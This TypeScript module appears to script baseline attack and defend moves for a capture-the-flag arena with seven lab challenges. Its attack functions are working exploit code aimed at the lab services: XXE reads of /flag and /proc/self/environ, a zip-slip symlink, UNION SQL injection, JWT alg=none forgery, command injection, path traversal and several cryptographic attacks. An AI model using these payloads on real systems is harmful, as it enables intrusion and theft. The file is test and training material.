import { resolve } from "node:path";
import { readFileSync } from "node:fs";
import type { ChallengeId, SectorId } from "../types.js";
import type { FighterHooks, ScriptedPlanOptions, Step } from "./scripted.js";

interface PatchSpec {
  path: string;
  replacements: Array<[string, string]>;
  note: string;
}

const PATCH_SPECS: Record<string, PatchSpec> = JSON.parse(
  readFileSync(resolve(import.meta.dirname, "./patches.json"), "utf8"),
) as Record<string, PatchSpec>;

/**
 * Materialise a patch as a shell command. The replacement spec lives in
 * patches.json and is passed to Python as base64 JSON, so no shell or string
 * escaping can corrupt it.
 */
function patchBody(key: string): string {
  const spec = PATCH_SPECS[key];
  if (!spec) throw new Error(`unknown patch: ${key}`);
  const payload = Buffer.from(JSON.stringify(spec)).toString("base64");
  return `python3 - <<'PY'
import base64, json
spec = json.loads(base64.b64decode("${payload}"))
p = spec["path"]
s = open(p).read()
for old, new in spec["replacements"]:
    if old not in s:
        raise SystemExit("missing replacement in " + p)
    s = s.replace(old, new)
open(p, "w").write(s)
print("patched " + p)
PY
challengectl restart`;
}

function applyDef(opts: ScriptedPlanOptions, patch: string, sector: SectorId, note: string, doneLabel: string) {
  return async (h: FighterHooks): Promise<string> => {
    if (opts.allowForkTest) {
      const probe = await h.forkTest(patch, sector, note);
      if (!probe.passed) return `fork_test aborted: ${probe.summary}`;
    }
    const res = await h.shell(patch);
    return `${doneLabel}, exit ${res.exitCode}`;
  };
}

function flagFrom(body: string): string | undefined {
  return /FLAG\{[^}]+\}/.exec(body)?.[0];
}

function attack(label: string, sector: SectorId, run: (h: FighterHooks) => Promise<string>): Step {
  return { label, sector, run };
}

function submit(body: string, h: FighterHooks): Promise<string> {
  const flag = flagFrom(body);
  if (!flag) return Promise.resolve(`no flag in response`);
  return h.submitFlag(flag).then((v) => `captured (${v.accepted ? "accepted" : v.message})`);
}

/* --------------------------------------------------------------- CIPHER-86 */

const cipherPatches = {
  tokenHmac: patchBody("cipherPatches.tokenHmac"),
  keystream: patchBody("cipherPatches.keystream"),
  macHmac: patchBody("cipherPatches.macHmac"),
  prng: patchBody("cipherPatches.prng"),};

function cipherDefends(opts: ScriptedPlanOptions): Step[] {
  return [
    { label: "HMAC-sign console tokens", sector: "A1", run: applyDef(opts, cipherPatches.tokenHmac, "A1", "HMAC sign token", "token signed") },
    { label: "use a fresh keystream per message", sector: "A2", run: applyDef(opts, cipherPatches.keystream, "A2", "nonce keystream", "keystream rotated") },
    { label: "replace prefix MAC with HMAC", sector: "B1", run: applyDef(opts, cipherPatches.macHmac, "B1", "HMAC mac", "mac keyed") },
    { label: "seal the predictable alarm code", sector: "B2", run: applyDef(opts, cipherPatches.prng, "B2", "secure alarm", "alarm sealed") },
  ];
}

function cipherAttacks(): Step[] {
  return [
    attack("splice an admin ECB block", "A1", async (h) => {
      const t = await h.http("POST", "/token", JSON.stringify({ username: "&role=admin" }));
      const token = /"token":\s*"([^"]+)"/.exec(t.body)?.[1] ?? "";
      const raw = Buffer.from(token, "base64");
      if (raw.length < 32) return "token too short";
      const forged = raw.subarray(16, 32).toString("base64");
      const res = await h.http("GET", "/console", undefined, `Bearer ${forged}`);
      return submit(res.body, h).then((m) => `ECB splice: ${m}`);
    }),
    attack("recover the reused keystream", "A2", async (h) => {
      const known = "NOMINAL-86-KEYSTREAM";
      const p1 = await h.http("POST", "/pad", JSON.stringify({ msg: known }));
      const c1 = /"cipher":\s*"([^"]+)"/.exec(p1.body)?.[1] ?? "";
      const secret = await h.http("GET", "/pad/secret");
      const c2 = /"cipher":\s*"([^"]+)"/.exec(secret.body)?.[1] ?? "";
      if (!c1 || !c2) return "no cipher";
      const a = Buffer.from(c1, "base64");
      const b = Buffer.from(c2, "base64");
      const out = Buffer.alloc(Math.min(a.length, b.length));
      for (let i = 0; i < out.length; i += 1) out[i] = (a[i] ?? 0) ^ known.charCodeAt(i % known.length) ^ (b[i] ?? 0);
      const text = out.toString();
      return submit(text, h).then((m) => `keystream: ${m}`);
    }),
    attack("extend the prefix MAC", "B1", async (h) => {
      const base = "NOMINAL-86";
      const mac = await h.http("GET", `/mac?msg=${encodeURIComponent(base)}`);
      const mac0 = /"mac":\s*"([0-9a-f]+)"/.exec(mac.body)?.[1] ?? "";
      if (!mac0) return "no mac";
      const { createHash } = await import("node:crypto");
      const baseBuf = Buffer.from(base);
      const first = Buffer.concat([baseBuf, Buffer.alloc(-baseBuf.length & 31)]);
      const suffix = Buffer.alloc(32);
      Buffer.from("RELEASE").copy(suffix);
      const state = createHash("sha256").update(Buffer.concat([Buffer.from(mac0, "hex"), suffix])).digest();
      const msg = Buffer.concat([first, Buffer.from("RELEASE")]).toString("latin1");
      const res = await h.http("GET", `/release?msg=${encodeURIComponent(msg)}&mac=${state.toString("hex")}`);
      return submit(res.body, h).then((m) => `length ext: ${m}`);
    }),
    attack("replay the predictable alarm code", "B2", async (h) => {
      const nonce = await h.http("GET", "/nonce");
      const at = /"at":\s*(\d+)/.exec(nonce.body)?.[1];
      if (!at) return "nonce has no timestamp; cannot replay";
      for (const t of [Number(at), Number(at) - 1, Number(at) + 1]) {
        const state = (Math.imul(1103515245, t) + 12345) & 0x7fffffff;
        const code = String(100000 + (state % 900000));
        const res = await h.http("GET", `/disarm?code=${code}`);
        const flag = flagFrom(res.body);
        if (flag) return submit(res.body, h).then((m) => `PRNG replay: ${m}`);
      }
      return "alarm held";
    }),
  ];
}

/* --------------------------------------------------------------- PARSER-87 */

const parserPatches = {
  xxe: patchBody("parserPatches.xxe"),
  dup: patchBody("parserPatches.dup"),
  zip: patchBody("parserPatches.zip"),
  norm: patchBody("parserPatches.norm"),};

function parserDefends(opts: ScriptedPlanOptions): Step[] {
  return [
    { label: "disable SYSTEM entities", sector: "A1", run: applyDef(opts, parserPatches.xxe, "A1", "block XXE", "XXE blocked") },
    { label: "authorise the same role the guard checks", sector: "A2", run: applyDef(opts, parserPatches.dup, "A2", "unify duplicate keys", "role unified") },
    { label: "confine archive extraction", sector: "B1", run: applyDef(opts, parserPatches.zip, "B1", "zip slip guard", "archive confined") },
    { label: "guard the normalised media path", sector: "B2", run: applyDef(opts, parserPatches.norm, "B2", "path normal guard", "media confined") },
  ];
}

function parserAttacks(): Step[] {
  return [
    attack("read a file through an XML entity", "A1", async (h) => {
      const flagPath = await h.http("GET", "/health").then((r) => (r.status === 200 ? "" : ""));
      void flagPath;
      const xml = `<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///flag">]><dispatch><unit>&x;</unit></dispatch>`;
      const res = await h.http("POST", "/dispatch", xml);
      return submit(res.body, h).then((m) => `XXE: ${m}`);
    }),
    attack("smuggle a second role value", "A2", async (h) => {
      const res = await h.http("GET", "/grant?role=admin&role=auditor");
      return submit(res.body, h).then((m) => `dup-key: ${m}`);
    }),
    attack("zip-slip a link to the flag", "B1", async (h) => {
      const envXml = `<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///proc/self/environ">]><dispatch><unit>&x;</unit></dispatch>`;
      const envRes = await h.http("POST", "/dispatch", envXml);
      const path = /FLAG_PATH=([^"\\]+)/.exec(envRes.body)?.[1] ?? "/flag";
      const name = `../../flag_${Math.random().toString(36).slice(2, 8)}`;
      const zip = buildZipSymlink(name, path);
      await h.http("POST", "/archive", JSON.stringify({ zip }));
      const res = await h.http("GET", `/archive/file?name=${encodeURIComponent(name)}`);
      return submit(res.body, h).then((m) => `zip slip: ${m}`);
    }),
    attack("normalise past the media prefix", "B2", async (h) => {
      const res = await h.http("GET", "/media/assets/x%2f..%2f..%2fflag_link");
      return submit(res.body, h).then((m) => `path norm: ${m}`);
    }),
  ];
}

function buildZipSimple(name: string): string {
  const entries = [{ name, content: "slip", mode: 0o100644 }];
  const local: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  for (const e of entries) {
    const nb = Buffer.from(e.name);
    const data = Buffer.from(e.content);
    const crc = crc32Simple(data);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(data.length, 18);
    lh.writeUInt32LE(data.length, 22);
    lh.writeUInt16LE(nb.length, 26);
    local.push(lh, nb, data);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(data.length, 20);
    ch.writeUInt32LE(data.length, 24);
    ch.writeUInt16LE(nb.length, 28);
    ch.writeUInt32LE(((e.mode & 0xffff) * 0x10000) >>> 0, 38);
    ch.writeUInt32LE(offset, 42);
    central.push(ch, nb);
    offset += lh.length + nb.length + data.length;
  }
  const cd = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(cd.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...local, cd, end]).toString("base64");
}

function buildZipSymlink(name: string, target: string): string {
  const entries = [{ name, content: target, mode: 0o120777 }];
  const local: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  for (const e of entries) {
    const nb = Buffer.from(e.name);
    const data = Buffer.from(e.content);
    const crc = crc32Simple(data);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(data.length, 18);
    lh.writeUInt32LE(data.length, 22);
    lh.writeUInt16LE(nb.length, 26);
    local.push(lh, nb, data);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(data.length, 20);
    ch.writeUInt32LE(data.length, 24);
    ch.writeUInt16LE(nb.length, 28);
    ch.writeUInt32LE(((e.mode & 0xffff) * 0x10000) >>> 0, 38);
    ch.writeUInt32LE(offset, 42);
    central.push(ch, nb);
    offset += lh.length + nb.length + data.length;
  }
  const cd = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(cd.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...local, cd, end]).toString("base64");
}

function crc32Simple(buf: Buffer): number {
  let c = 0xffffffff;
  for (const byte of buf) {
    c ^= byte;
    for (let k = 0; k < 8; k += 1) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
  }
  return (c ^ 0xffffffff) >>> 0;
}

/* ---------------------------------------------------------------- STATE-88 */

const statePatches = {
  transfer: patchBody("statePatches.transfer"),
  workflow: patchBody("statePatches.workflow"),
  qty: patchBody("statePatches.qty"),
  session: patchBody("statePatches.session"),};

function stateDefends(opts: ScriptedPlanOptions): Step[] {
  return [
    { label: "serialise balance check and debit", sector: "A1", run: applyDef(opts, statePatches.transfer, "A1", "lock transfer", "transfer locked") },
    { label: "enforce workflow order", sector: "A2", run: applyDef(opts, statePatches.workflow, "A2", "enforce workflow", "workflow enforced") },
    { label: "reject negative quantities", sector: "B1", run: applyDef(opts, statePatches.qty, "B1", "qty sign guard", "quantity guarded") },
    { label: "refuse privileged session minting", sector: "B2", run: applyDef(opts, statePatches.session, "B2", "session mint guard", "sessions guarded") },
  ];
}

function stateAttacks(): Step[] {
  return [
    attack("race two concurrent transfers", "A1", async (h) => {
      const body = JSON.stringify({ to: "attacker", amount: 800 });
      await Promise.all(Array.from({ length: 6 }, () => h.http("POST", "/transfer", body)));
      const res = await h.http("GET", "/balance");
      return submit(res.body, h).then((m) => `double spend: ${m}`);
    }),
    attack("skip workflow approval", "A2", async (h) => {
      await h.http("POST", "/wf/advance", JSON.stringify({ to: "APPROVED", force: true, user: "attacker" }));
      const res = await h.http("POST", "/wf/execute", "{}");
      return submit(res.body, h).then((m) => `workflow skip: ${m}`);
    }),
    attack("mint credit with negative quantity", "B1", async (h) => {
      for (let i = 0; i < 4; i += 1) {
        const res = await h.http("POST", "/cart", JSON.stringify({ sku: "A-1", qty: -30 }));
        const flag = flagFrom(res.body);
        if (flag) return submit(res.body, h).then((m) => `negative qty: ${m}`);
      }
      return "cart sign guard held";
    }),
    attack("predict the commander session id", "B2", async (h) => {
      const { createHash } = await import("node:crypto");
      const sid = createHash("sha256").update("commander").digest("hex").slice(0, 16);
      const res = await h.http("GET", "/session/whoami", undefined, `Bearer ${sid}`);
      return submit(res.body, h).then((m) => `session: ${m}`);
    }),
  ];
}

/* -------------------------------------------------------------- SYSCALL-89 */

const syscallPatches = {
  fmt: patchBody("syscallPatches.fmt"),
  report: patchBody("syscallPatches.report"),
  index: patchBody("syscallPatches.index"),
  copy: patchBody("syscallPatches.copy"),};

function syscallDefends(opts: ScriptedPlanOptions): Step[] {
  return [
    { label: "stop using attacker text as format", sector: "A1", run: applyDef(opts, syscallPatches.fmt, "A1", "format string fix", "format sealed") },
    { label: "clamp the snprintf length", sector: "A2", run: applyDef(opts, syscallPatches.report, "A2", "length clamp", "length clamped") },
    { label: "reject negative slot indexes", sector: "B1", run: applyDef(opts, syscallPatches.index, "B1", "index bounds", "index guarded") },
    { label: "NUL-terminate the copied tag", sector: "B2", run: applyDef(opts, syscallPatches.copy, "B2", "terminator fix", "copy terminated") },
  ];
}

function syscallAttacks(): Step[] {
  return [
    attack("leak the flag through %s", "A1", async (h) => {
      const res = await h.http("GET", "/env/echo?text=%25s");
      return submit(res.body, h).then((m) => `format string: ${m}`);
    }),
    attack("over-read the report length", "A2", async (h) => {
      const res = await h.http("GET", `/env/report?unit=${"A".repeat(90)}`);
      return submit(res.body, h).then((m) => `length overread: ${m}`);
    }),
    attack("read a negative slot index", "B1", async (h) => {
      const res = await h.http("GET", "/env/slot?i=-4");
      return submit(res.body, h).then((m) => `negative index: ${m}`);
    }),
    attack("read past the unterminated tag", "B2", async (h) => {
      const res = await h.http("GET", `/env/copy?tag=${"B".repeat(16)}`);
      return submit(res.body, h).then((m) => `unterminated: ${m}`);
    }),
  ];
}

/* --------------------------------------------------------------- SUPPLY-90 */

const supplyPatches = {
  debug: patchBody("supplyPatches.debug"),
  evalHook: patchBody("supplyPatches.evalHook"),
  token: patchBody("supplyPatches.token"),
  traversal: patchBody("supplyPatches.traversal"),};

function supplyDefends(opts: ScriptedPlanOptions): Step[] {
  return [
    { label: "remove the vendored debug dump", sector: "A1", run: applyDef(opts, supplyPatches.debug, "A1", "remove debug", "debug removed") },
    { label: "constrain the settings formula", sector: "A2", run: applyDef(opts, supplyPatches.evalHook, "A2", "constrain eval", "formula guarded") },
    { label: "remove the hardcoded backup token", sector: "B1", run: applyDef(opts, supplyPatches.token, "B1", "remove token", "token removed") },
    { label: "confine the metrics snapshot path", sector: "B2", run: applyDef(opts, supplyPatches.traversal, "B2", "confine snapshot", "metrics confined") },
  ];
}

function supplyAttacks(): Step[] {
  return [
    attack("trigger the vendored debug dump", "A1", async (h) => {
      const res = await h.http("GET", "/api/ping", undefined, "Bearer SUPPLY-DEBUG");
      return submit(res.body, h).then((m) => `debug dump: ${m}`);
    }),
    attack("evaluate a formula that reads the flag", "A2", async (h) => {
      const res = await h.http("POST", "/api/settings", JSON.stringify({ formula: "flag" }));
      return submit(res.body, h).then((m) => `eval hook: ${m}`);
    }),
    attack("use the hardcoded backup token", "B1", async (h) => {
      const res = await h.http("GET", "/api/auth?token=SUPPLY-BACKUP-7c4d9");
      return submit(res.body, h).then((m) => `hardcoded token: ${m}`);
    }),
    attack("traverse the snapshot path", "B2", async (h) => {
      const res = await h.http("GET", "/api/metrics?snapshot=../../flag");
      return submit(res.body, h).then((m) => `traversal: ${m}`);
    }),
  ];
}

/* --------------------------------------------------------------- MIRAGE-91 */

const miragePatches = {
  sql: patchBody("miragePatches.sql"),
  exportGuard: patchBody("miragePatches.exportGuard"),
  jwt: patchBody("miragePatches.jwt"),
  exec: patchBody("miragePatches.exec"),};

function mirageDefends(opts: ScriptedPlanOptions): Step[] {
  return [
    { label: "parameterize vault lookups", sector: "A1", run: applyDef(opts, miragePatches.sql, "A1", "parameterize SQL", "vault parameterized") },
    { label: "confine export reads", sector: "A2", run: applyDef(opts, miragePatches.exportGuard, "A2", "confine export", "export confined") },
    { label: "refuse alg=none tokens", sector: "B1", run: applyDef(opts, miragePatches.jwt, "B1", "pin JWT", "JWT pinned") },
    { label: "allowlist exec commands", sector: "B2", run: applyDef(opts, miragePatches.exec, "B2", "allowlist exec", "exec allowlisted") },
  ];
}

function mirageAttacks(): Step[] {
  return [
    attack("UNION SQLi on the vault", "A1", async (h) => {
      const q = encodeURIComponent("0 UNION SELECT 99, label, secret FROM classified");
      const res = await h.http("GET", `/vault?id=${q}`);
      return submit(res.body, h).then((m) => `SQLi: ${m}`);
    }),
    attack("path traversal on export", "A2", async (h) => {
      const res = await h.http("GET", "/export?f=../../flag");
      return submit(res.body, h).then((m) => `LFI: ${m}`);
    }),
    attack("forged alg=none admin token", "B1", async (h) => {
      const header = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url");
      const body = Buffer.from(JSON.stringify({ sub: "analyst", role: "admin" })).toString("base64url");
      const res = await h.http("GET", "/admin/secrets", undefined, `Bearer ${header}.${body}.`);
      return submit(res.body, h).then((m) => `JWT: ${m}`);
    }),
    attack("shell injection on exec", "B2", async (h) => {
      const res = await h.http("GET", `/exec/run?cmd=${encodeURIComponent("cat $FLAG_PATH")}`);
      return submit(res.body, h).then((m) => `CMDI: ${m}`);
    }),
  ];
}

/* -------------------------------------------------------------- ROOTKIT-92 */

const rootkitPatches = {
  implant: patchBody("rootkitPatches.implant"),
  keys: patchBody("rootkitPatches.keys"),
  token: patchBody("rootkitPatches.token"),
  diag: patchBody("rootkitPatches.diag"),};

function rootkitDefends(opts: ScriptedPlanOptions): Step[] {
  return [
    { label: "disable the self-healing watchdog", sector: "B2", run: applyDef(opts, rootkitPatches.implant, "B2", "disable watchdog", "watchdog disabled") },
    { label: "revoke the rogue operator key", sector: "A2", run: applyDef(opts, rootkitPatches.keys, "A2", "revoke rogue key", "keys revoked") },
    { label: "revoke the diagnostic token", sector: "B1", run: applyDef(opts, rootkitPatches.token, "B1", "revoke diag token", "token revoked") },
    { label: "remove the diagnostic route", sector: "A1", run: applyDef(opts, rootkitPatches.diag, "A1", "remove diag route", "diag removed") },
  ];
}

function rootkitAttacks(): Step[] {
  return [
    attack("read the implant diagnostic route", "A1", async (h) => {
      const res = await h.http("GET", "/status/diag");
      return submit(res.body, h).then((m) => `implant: ${m}`);
    }),
    attack("authenticate with the rogue key", "A2", async (h) => {
      const res = await h.http("GET", "/ops/whoami", undefined, "Bearer ROOTKIT-BACKDOOR");
      return submit(res.body, h).then((m) => `rogue key: ${m}`);
    }),
    attack("read the commander entry via diagnostic", "B1", async (h) => {
      const res = await h.http("GET", "/ledger?entry_id=1");
      return submit(res.body, h).then((m) => `diag ledger: ${m}`);
    }),
    attack("read the watchdog beacon", "B2", async (h) => {
      for (let i = 0; i < 4; i += 1) {
        const res = await h.http("GET", "/watch/beacon");
        const flag = flagFrom(res.body);
        if (flag) return submit(res.body, h).then((m) => `beacon: ${m}`);
      }
      return "beacon absent";
    }),
  ];
}

/* ------------------------------------------------------------------ export */

export function extraAttacks(id: ChallengeId): Step[] {
  if (id === "cipher86") return cipherAttacks();
  if (id === "parser87") return parserAttacks();
  if (id === "state88") return stateAttacks();
  if (id === "syscall89") return syscallAttacks();
  if (id === "supply90") return supplyAttacks();
  if (id === "mirage91") return mirageAttacks();
  if (id === "rootkit92") return rootkitAttacks();
  return [];
}

export function extraDefends(id: ChallengeId, opts: ScriptedPlanOptions): Step[] {
  if (id === "cipher86") return cipherDefends(opts);
  if (id === "parser87") return parserDefends(opts);
  if (id === "state88") return stateDefends(opts);
  if (id === "syscall89") return syscallDefends(opts);
  if (id === "supply90") return supplyDefends(opts);
  if (id === "mirage91") return mirageDefends(opts);
  if (id === "rootkit92") return rootkitDefends(opts);
  return [];
}

/** All new-pool patch bodies keyed by challenge + sector, for scripted runs. */
export const POOL_PATCHES = {
  cipher86: {
    A1: cipherPatches.tokenHmac,
    A2: cipherPatches.keystream,
    B1: cipherPatches.macHmac,
    B2: cipherPatches.prng,
  },
  parser87: { A1: parserPatches.xxe, A2: parserPatches.dup, B1: parserPatches.zip, B2: parserPatches.norm },
  state88: { A1: statePatches.transfer, A2: statePatches.workflow, B1: statePatches.qty, B2: statePatches.session },
  syscall89: { A1: syscallPatches.fmt, A2: syscallPatches.report, B1: syscallPatches.index, B2: syscallPatches.copy },
  supply90: { A1: supplyPatches.debug, A2: supplyPatches.evalHook, B1: supplyPatches.token, B2: supplyPatches.traversal },
  mirage91: { A1: miragePatches.sql, A2: miragePatches.exportGuard, B1: miragePatches.jwt, B2: miragePatches.exec },
  rootkit92: { A1: rootkitPatches.diag, A2: rootkitPatches.keys, B1: rootkitPatches.token, B2: rootkitPatches.implant },
} as const;

